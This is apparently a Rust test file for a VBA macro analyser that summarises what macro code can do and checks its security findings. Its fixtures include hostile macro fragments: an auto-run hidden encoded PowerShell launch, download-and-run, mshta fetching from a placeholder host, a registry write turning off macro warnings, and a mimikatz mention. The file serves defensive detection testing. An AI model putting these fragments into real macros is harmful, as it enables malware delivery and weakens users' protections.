//! AT-MAC-06: what the summary says about code with known answers, and what it never says.
use super::*;
use crate::intake::Severity;

fn say(source: &str) -> Summary {
    of(source, ["Helper"].into_iter())
}
fn has(list: &[Said], text: &str) -> bool {
    list.iter().any(|s| s.says.contains(text))
}
fn lines_of(list: &[Said], text: &str) -> Vec<u32> {
    let found = list.iter().find(|s| s.says.contains(text));
    found.map(|s| s.lines.clone()).unwrap_or_default()
}

/// Code, and what it can do. Everything else has to be listed as not found.
const DOES: &[(&str, &[Ability])] = &[
    ("Range(\"A1\").Value = Trim(Range(\"A2\").Value)", &[]),
    ("MsgBox \"Done\"", &[]),
    ("Private Sub Workbook_Open()\nEnd Sub", &[Itself]),
    ("Sub AutoOpen()\nEnd Sub", &[Itself]),
    (
        "Private Sub Worksheet_Change(ByVal Target As Range)\nEnd Sub",
        &[Itself],
    ),
    ("Private WithEvents app As Application", &[Itself]),
    ("Application.OnTime Now + 1, \"Later\"", &[Itself]),
    ("Shell \"notepad.exe\", vbNormalFocus", &[Programs]),
    ("x = Shell(path)", &[Programs]),
    ("VBA.Interaction.Shell path", &[Programs]),
    ("If ready Then Shell path", &[Programs]),
    ("sHeLl    path", &[Programs]),
    ("Shell _\n    path", &[Programs]),
    ("[Shell] path", &[Programs]),
    (
        "Set s = CreateObject(\"WScript.Shell\")",
        &[Programs, Settings],
    ),
    (
        "Set s = CreateObject(\"WScr\" & \"ipt.Sh\" + \"ell\")",
        &[Programs, Settings],
    ),
    (
        "Set s = CreateObject _\n  (\"WScript.Shell\")",
        &[Programs, Settings],
    ),
    ("Dim s As New WshShell", &[Programs, Settings]),
    (
        "Set w = GetObject(\"winmgmts:\\\\\" & pc & \"\\root\\cimv2\")",
        &[Programs, Settings],
    ),
    ("Set h = CreateObject(\"MSXML2.XMLHTTP.6.0\")", &[Internet]),
    ("Dim h As New MSXML2.XMLHTTP60", &[Internet]),
    (
        "ThisWorkbook.FollowHyperlink \"https://example.org\"",
        &[Internet, Open],
    ),
    (
        "Set o = CreateObject(\"Outlook.Application\")",
        &[Email, Office],
    ),
    (
        "Set o = GetObject(, \"Outlook.Application\")",
        &[Email, Office],
    ),
    ("Dim o As New Outlook.Application", &[Email, Office]),
    ("ActiveWorkbook.SendMail who", &[Email]),
    ("Set b = Workbooks.Open(path)", &[Open]),
    ("Open path For Input As #1", &[Open]),
    ("Open path For Output As #1", &[Change]),
    ("Open path For Binary As #1", &[Open, Change]),
    ("If Dir(path) = \"\" Then MkDir path", &[Open, Change]),
    ("ActiveWorkbook.SaveAs path", &[Change]),
    ("With ActiveWorkbook: .Save: End With", &[Change]),
    ("SaveCopyAs path", &[Change]),
    ("Set d = OpenDatabase(path)", &[Data]),
    ("book.Close SaveChanges:=True", &[Change]),
    ("Name old As fresh", &[Change]),
    (
        "Set f = CreateObject(\"Scripting.FileSystemObject\")",
        &[Open, Change, Delete],
    ),
    ("Kill path", &[Delete]),
    ("10 Kill path", &[Delete]),
    ("If old Then Kill path Else Beep", &[Delete]),
    ("SaveSetting \"a\", \"b\", \"c\", 1", &[Settings]),
    ("Application.DisplayAlerts = False", &[Settings]),
    ("Set w = CreateObject(\"Word.Application\")", &[Office]),
    ("Set c = CreateObject(\"ADODB.Connection\")", &[Data]),
    ("s.QueryTables.Add where, place", &[Data, Internet, Open]),
    ("ThisWorkbook.VBProject.VBComponents.Import path", &[Code]),
    ("Application.SendKeys \"{F5}\"", &[Keys]),
    (
        "Private Declare PtrSafe Function Go Lib \"shell32\" Alias \"ShellExecuteA\" () As Long",
        &[Programs],
    ),
    (
        "Declare Function URLDownloadToFileA Lib \"urlmon\" () As Long",
        &[Internet, Change],
    ),
];
#[test]
fn it_says_what_code_does_and_nothing_more() {
    for (source, about) in DOES {
        let said = say(source);
        let missing: Vec<_> = ALL.iter().filter(|a| !about.contains(a)).collect();
        let absent: Vec<_> = missing.iter().map(|a| a.phrase()).collect();
        assert_eq!(said.absent, absent, "{source}: {said:?}");
        assert_eq!(said.can.is_empty(), about.is_empty(), "{source}: {said:?}");
        assert_eq!(said.unsure, [], "{source}");
        assert!(said.can.iter().all(|s| !s.lines.is_empty()), "{source}");
    }
    // Every ability has an example, so a new one can't be added without.
    for a in ALL {
        assert!(DOES.iter().any(|(_, about)| about.contains(&a)), "{a:?}");
    }
}
#[test]
fn comments_text_and_names_never_count_as_doing_something() {
    for source in [
        "' Shell \"cmd.exe\"",
        "Rem Kill path",
        "x = 1: Rem Kill path",
        "If x Then Rem Kill path",
        "x = 1 ' Workbooks.Open path",
        "' a comment that goes on _\nShell path",
        "' and on _\n  and on _\n  Kill path",
        "MsgBox \"Shell path\"",
        "MsgBox \"Kill \"\" path\"",
        "MsgBox \"See https://example.org for help\"",
        "MsgBox \"Ask for powershell\"",
        "s = \"Sub Workbook_Open()\"",
        "Dim shell As Object",
        "shell = 1",
        "x = thing.Shell",
        "If kill Then x = 1",
        "Dim name As String",
        "Name = \"Budget\"",
        "Private Type Person\n    Name As String\n    Name(1 To 5) As String\nEnd Type",
        "If Application.DisplayAlerts = True Then x = 1",
        "x.Save = True",
        "Sub Workbook_Opening2()\nEnd Sub",
        "GoTo kill",
        "kill:",
        "book.Close SaveChanges:=False",
    ] {
        let said = say(source);
        assert_eq!(said.can, [], "{source}");
        assert_eq!(said.hides, [], "{source}");
    }
}
#[test]
fn what_the_rules_cant_tell_is_said_and_never_called_not_found() {
    for (source, text, about) in [
        (
            "MsgBox \"See https://example.org\"",
            "Mentions connecting to the internet",
            Internet,
        ),
        (
            "s = \"powershell -file a.ps1\"",
            "Mentions starting programs",
            Programs,
        ),
        (
            "' it goes on _\nShell path",
            "Mentions starting programs",
            Programs,
        ),
        ("x.Run what", "Runs something", Programs),
        ("x.Open what", "Opens something", Open),
        ("x.Send", "Sends something", Email),
        (
            "Sub Kill(x)\nEnd Sub\nSub A()\nKill 1\nEnd Sub",
            "of its own called Kill",
            Delete,
        ),
        (
            "Set l = GetObject(\"LDAP://rootDSE\")",
            "Uses something at an address (LDAP://rootDSE)",
            Internet,
        ),
        (
            "Sub Frame1_Layout()\nEnd Sub",
            "like those that Office runs by itself (Frame1_Layout)",
            Itself,
        ),
    ] {
        let said = say(source);
        assert!(has(&said.unsure, text), "{source}: {said:?}");
        assert!(!said.absent.contains(&about.phrase()), "{source}");
        assert_eq!(said.can, [], "{source}");
    }
    let said =
        say("Set a = CreateObject(\"Acme.Thing\")\nSet b = New Other.Thing\nSet c = New Helper");
    assert!(has(&said.unsure, "don\u{2019}t know (Acme.Thing)"));
    assert!(has(&said.unsure, "don\u{2019}t know (Other.Thing)"));
    assert_eq!(
        said.unsure.len(),
        2,
        "the file's own class is code that's here"
    );
    // It's plain what x.Open is once something that opens has been found.
    assert_eq!(say("Set b = Workbooks.Open(p)\nx.Open").unsure, []);
    // VBA's own Kill is the real one, whatever the file has.
    let said = say("Sub Kill(x)\nEnd Sub\nSub A()\nVBA.Kill 1\nEnd Sub");
    assert!(has(&said.can, "Delete"));
}
#[test]
fn code_that_hides_what_it_does_is_said_first() {
    let spelled = format!("x = {}", ["Chr(65)"; 25].join(" & "));
    let long = format!("x = \"{}\"", "QUJD".repeat(60));
    for (source, text) in [
        ("Set o = CreateObject(what)", "works out which one"),
        (
            "Set o = CreateObject(\"WScript.\" & what)",
            "works out which one",
        ),
        (
            "Set o = CreateObject(Chr(87) & \"Script.Shell\")",
            "works out which one",
        ),
        (
            "Set o = CreateObject(\"WScript.Shell\"",
            "works out which one",
        ),
        (
            "Set o = GetObject(\"new:72C24DD5-D70A-438B-8A42-98424B88AFB8\")",
            "named by its ID",
        ),
        ("CallByName x, y, 1", "Picks what to use by its name"),
        ("Application.Run what", "Picks which macro to run"),
        (
            "Application.Run \"Other.xlsm!Go\"",
            "can be in another file",
        ),
        (
            "x = ExecuteExcel4Macro(\"EXEC(1)\")",
            "old kind of Excel macro",
        ),
        ("x = StrReverse(\"llehS\")", "back to front"),
        ("x = Evaluate(\"A\" & n)", "formula"),
        ("Application.SendKeys \"x\"", "Presses keys"),
        ("m.CodeModule.AddFromString text", "Can change macro code"),
        (
            "Declare Sub Sleep Lib \"kernel32\" (ByVal ms As Long)",
            "isn\u{2019}t in this file",
        ),
        ("Sh\u{200b}ell path", "can\u{2019}t be seen"),
        (&spelled, "one character at a time"),
        (&long, "unreadable text"),
    ] {
        assert!(has(&say(source).hides, text), "{source}: {:?}", say(source));
    }
    assert_eq!(say("Application.Run \"Tidy\"").hides, []);
    assert_eq!(say("x = Chr(10) & Chr(34)").hides, []);
}
#[test]
fn every_line_says_where() {
    let said = say("x = 1\nKill a\ny = 2\nKill b\nIf z Then Kill c: Kill d");
    assert_eq!(lines_of(&said.can, "Delete"), [2, 4, 5]);
    let said = say(&"Kill a\n".repeat(20));
    assert_eq!(lines_of(&said.can, "Delete"), [1, 2, 3, 4, 5]);
    assert_eq!(said.can[0].more, 15);
}
/// The findings and this read the same code. If a rule is added there and nobody thinks of this, the page could say that
/// something wasn't found right above a finding that points at it.
#[test]
fn nothing_a_finding_points_at_is_called_not_found() {
    let rules = super::super::RULES.split("mod tests {").next().unwrap();
    let rule = |t: &&str| {
        t.contains('-')
            && t.bytes().all(|b| b.is_ascii_lowercase() || b == b'-')
            && !t.starts_with('-')
    };
    let mut names: Vec<&str> = rules.split('"').filter(rule).collect();
    names.sort_unstable();
    names.dedup();
    assert!(names.len() > 18, "{names:?}");
    for name in names {
        assert!(FINDINGS.iter().any(|(r, _, _)| *r == name), "{name}");
    }
    for source in CODE
        .iter()
        .map(|(s, _)| *s)
        .chain(DOES.iter().map(|(s, _)| *s))
    {
        let said = say(source);
        for f in review(source) {
            let about = FINDINGS
                .iter()
                .filter(|(r, d, _)| *r == f.rule && f.detail.starts_with(d));
            assert!(about.clone().count() > 0, "{}: {}", f.rule, f.detail);
            for a in about.flat_map(|(_, _, a)| a.iter()) {
                assert!(!said.absent.contains(&a.phrase()), "{source}: {}", f.detail);
            }
        }
    }
}
/// What the page says it looked for comes from the rules themselves.
#[test]
fn it_only_says_not_found_for_what_it_looks_for() {
    for a in ALL {
        let looked = SIGNS
            .iter()
            .any(|s| s.goes == Goes::Can && s.about.contains(&a) && !s.names.is_empty());
        assert!(looked, "{a:?}");
    }
    let nothing = say("x = 1");
    assert_eq!(nothing.absent.len(), ALL.len());
    // With more findings than fit, nobody knows what was left out.
    let many: String = (0..600)
        .map(|i| format!("Declare Function f{i} Lib \"lib{i}\" () As Long\n"))
        .collect();
    let said = say(&many);
    assert_eq!(said.absent, [""; 0]);
    assert!(has(&said.hides, "more to point out"));
    assert!(said.hides.iter().all(|s| !s.lines.contains(&0)));
}
#[test]
fn it_never_judges() {
    let mut words: Vec<&str> = SIGNS.iter().map(|s| s.says).collect();
    words.extend(ALL.iter().map(|a| a.phrase()));
    words.extend(UNSEEN);
    words.extend([ABOUT, NOTHING, WHICH]);
    for text in words {
        let text = text.to_lowercase();
        for judging in [
            "safe",
            "harmless",
            "risk",
            "trust",
            "clean",
            "dangerous",
            "malicious",
            "suspicious",
            "nothing to worry",
            "ok to",
        ] {
            assert!(!text.contains(judging), "{text}");
        }
    }
}
/// Code with findings that were known before this existed: the rule, how serious it is, and the line.
const CODE: &[(&str, &str)] = &[
    ("Sub Total()\n    Range(\"A1\").Value = 1\nEnd Sub", ""),
    ("Private Sub Workbook_Open()\n    Shell \"powershell -w hidden -enc SQBFAFgA\"\nEnd Sub", "high encoded-command 2, medium macro-autorun 1, medium macro-runs-program 2"),
    ("Set h = CreateObject(\"MSXML2.XMLHTTP\")\ns.SaveToFile p, 2\nShell p", "high macro-download-and-run 1, medium network-command 1, medium macro-files 2, medium macro-runs-program 3"),
    ("Shell \"mshta http://x.example/a.hta\"", "high system-tool-abuse 1, medium network-command 1, medium macro-runs-program 1"),
    ("Declare PtrSafe Function VirtualAlloc Lib \"kernel32\" () As LongPtr", "high native-injection 1, medium macro-windows-api 1"),
    ("w.RegWrite \"HKCU\\Security\\VBAWarnings\", 1", "high macro-security-tamper 1, medium macro-registry 1"),
    ("' goes on _\nShell p", "medium macro-runs-program 2"),
    ("MsgBox \"cmd.exe\"", "medium macro-runs-program 1"),
    ("MsgBox \"mimikatz\"", "high credential-theft 1"),
    ("Kill a\nKill b", "medium macro-files 1"),
    ("Set o = CreateObject(x)", "medium macro-dynamic-code 1"),
    ("Dim c As ADODB.Connection", "low macro-database 1"),
    ("Set o = CreateObject(\"Outlook.Application\")", "medium macro-email 1"),
    ("GetObject(\"winmgmts:\")", "medium macro-wmi 1"),
    ("ThisWorkbook.VBProject.Name", "medium macro-changes-macros 1"),
    ("SendKeys \"x\"", "medium macro-sendkeys 1"),
    ("Application.DisplayAlerts = False\nSet b = Workbooks.Open(p)", ""),
];
/// What's blocked, and what's said about it, stays the same. The summary only reads what the findings say, and the rules
/// for those didn't change when it was added.
#[test]
fn the_findings_are_what_they_were() {
    for (source, expected) in CODE {
        let level = |s| match s {
            Severity::High => "high",
            Severity::Medium => "medium",
            _ => "low",
        };
        let found: Vec<_> = review(source)
            .iter()
            .map(|f| format!("{} {} {}", level(f.severity), f.rule, f.line.unwrap_or(0)))
            .collect();
        assert_eq!(found.join(", "), *expected, "{source}");
        say(source);
        assert_eq!(found.len(), review(source).len());
    }
}
#[test]
fn code_made_to_be_slow_is_read_quickly() {
    let all = [
        "CreateObject(".repeat(60_000),
        "Open a ".repeat(60_000),
        "x.y.".repeat(100_000) + "DisplayAlerts = 1",
        "Kill a: ".repeat(60_000),
        "New a.b.c.d.e.f ".repeat(20_000),
        "Sub Workbook_x(): ".repeat(20_000),
        (0..30_000).map(|n| format!("Sub Chart_{n}()\n")).collect(),
        "a _\n".repeat(100_000),
    ];
    for source in all {
        let started = crate::used();
        let said = say(&source);
        let took = crate::used() - started;
        assert!(took.as_secs() < 5, "{} took {took:?}", &source[..20]);
        for list in [&said.hides, &said.can, &said.unsure] {
            assert!(list.len() <= MOST + 2);
        }
    }
}
